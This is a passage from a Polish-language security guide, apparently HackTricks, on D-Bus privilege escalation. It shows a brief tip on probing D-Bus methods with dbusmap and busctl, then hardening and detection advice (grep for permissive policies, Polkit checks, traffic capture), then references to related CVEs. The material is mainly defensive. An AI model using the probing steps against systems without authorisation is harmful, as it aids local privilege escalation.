Użyj `dbusmap --enable-probes` lub ręcznego wywołania `busctl call`, aby potwierdzić, czy metoda jest dostępna, a następnie sprawdź XML zasad usługi i akcje Polkit, aby ustalić, **który podmiot** jest faktycznie poddawany autoryzacji.

---

## <span class="translation-source-anchor" id="hardening--detection-quick-wins"></span>Szybkie korzyści: wzmacnianie zabezpieczeń i wykrywanie

* Wyszukaj zasady z uprawnieniami do zapisu dla wszystkich lub otwarte dla *wysyłania/odbierania*:
  ```bash
  grep -R --color -nE '<allow (own|send_destination|receive_sender)="[^"]*"' /etc/dbus-1/system.d /usr/share/dbus-1/system.d
  ```
* Wymagaj Polkit dla niebezpiecznych metod — nawet proxy działające jako *root* powinny przekazywać PID *wywołującego* do `polkit_authority_check_authorization_sync()`, zamiast własnego.
* Odbieraj uprawnienia długo działającym procesom pomocniczym (użyj `sd_pid_get_owner_uid()`, aby zmienić przestrzenie nazw po połączeniu z magistralą).
* Jeśli nie możesz usunąć usługi, przynajmniej *ogranicz* ją do dedykowanej grupy Unix i ogranicz dostęp w jej zasadach XML.
* Działania zespołu Blue Team: przechwyć ruch w magistrali systemowej za pomocą `busctl capture > /var/log/dbus_$(date +%F).pcapng` i zaimportuj go do Wiresharka w celu wykrywania anomalii.

---

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Eskalacja uprawnień przez USBCreator D-Bus w Ubuntu Desktop](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/)
- [2] [CVE-2024-45752: usługa D-Bus pozwala na konfigurację dowolnemu użytkownikowi bez uprawnień](https://github.com/PixlOne/logiops/issues/473)
- [3] [dde-api-proxy: obejście uwierzytelniania w usłudze proxy D-Bus Deepin (CVE-2025-23222)](https://security.opensuse.org/2025/01/24/dde-api-proxy-privilege-escalation.html)
- [4] [D-Bus — Wikipedia](https://en.wikipedia.org/wiki/D-Bus)
- [5] [taviso/dbusmap — „Nmap dla D-Bus”](https://github.com/taviso/dbusmap)
- [6] [initstring/uptux](https://github.com/initstring/uptux)
- [7] [dbus.freedesktop.org — dokumentacja D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html)

{{#include ../../banners/hacktricks-training.md}}
